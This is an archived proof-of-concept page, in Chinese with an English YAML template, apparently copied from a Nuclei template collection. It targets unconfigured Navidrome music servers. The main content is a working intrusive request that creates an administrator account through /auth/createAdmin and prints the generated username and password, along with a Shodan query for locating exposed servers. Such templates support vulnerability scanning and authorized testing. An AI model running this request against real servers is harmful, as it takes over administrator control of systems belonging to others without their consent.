---
title: 'navidrome-admin-install: Navidrome Admin User Creation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: navidrome admin install
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/installer/navidrome-admin-install.yaml
biupoc_url: https://poc.biu.life/ti/xYxiCGhjNLILBkMC5U_HE8xb_83_MUFg7fj6B1NnGQh9HpuCsMK6KyuKX8cu0q6xgrLpIkyHS8ESjN3koV5IJ7jmssfr
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://www.navidrome.org/docs/getting-started/
- https://www.reddit.com/r/navidrome/comments/16qjqkf/how_to_create_new_admin_user_on_navidrome_after/
- https://forum.yunohost.org/t/navidrome-cant-create-initial-user/41640
- https://github.com/navidrome/navidrome/issues/3902
- https://docs.saltbox.dev/sandbox/apps/navidrome/
- https://blog.wellssanto.com/steps-to-setting-up-a-navidrome-server/
- https://swizzin.ltd/applications/navidrome
- https://linuxiac.com/install-navidrome-music-streaming-server-with-docker/
- https://www.navidrome.org/docs/usage/admin/
---

# navidrome-admin-install: Navidrome Admin User Creation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xYxiCGhjNLILBkMC5U_HE8xb_83_MUFg7fj6B1NnGQh9HpuCsMK6KyuKX8cu0q6xgrLpIkyHS8ESjN3koV5IJ7jmssfr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：navidrome admin install
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: navidrome-admin-install

info:
  name: Navidrome Admin User Creation
  author: DhiyaneshDK
  severity: critical
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"content="Navidrome""
  tags: navidrome,installer,misconfig,intrusive,vuln

variables:
  username: "admin"
  password: "{{to_lower(rand_text_alpha(8))}}"

http:
  - raw:
      - |
        POST /auth/createAdmin HTTP/1.1
        Host: {{Hostname}}
        content-type: application/json
        Origin: {{RootURL}}
        Referer: {{RootURL}}/app/


        {"username":"admin","password":"{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"isAdmin":true'

      - type: status
        status:
          - 200

    extractors:
      - type: dsl
        dsl:
          - '"USER: "+ username'
          - '"PASS: "+ password'
# digest: 4b0a00483046022100eb18133f407aca98652744622639f4a164cf25fcd0e5d39228483e34bbd1acf2022100ffdebecd0667016b43a2ec309d03055ffda6ad6c1d61b1cc8d8115a5d42708cd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_navidrome-admin-install-navidrome-admin-user-creation.yaml`](../../pocs/2025/2025_navidrome-admin-install-navidrome-admin-user-creation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/installer/navidrome-admin-install.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://www.navidrome.org/docs/getting-started/
- https://www.reddit.com/r/navidrome/comments/16qjqkf/how_to_create_new_admin_user_on_navidrome_after/
- https://forum.yunohost.org/t/navidrome-cant-create-initial-user/41640
- https://github.com/navidrome/navidrome/issues/3902
- https://docs.saltbox.dev/sandbox/apps/navidrome/
- https://blog.wellssanto.com/steps-to-setting-up-a-navidrome-server/
- https://swizzin.ltd/applications/navidrome
- https://linuxiac.com/install-navidrome-music-streaming-server-with-docker/
- https://www.navidrome.org/docs/usage/admin/
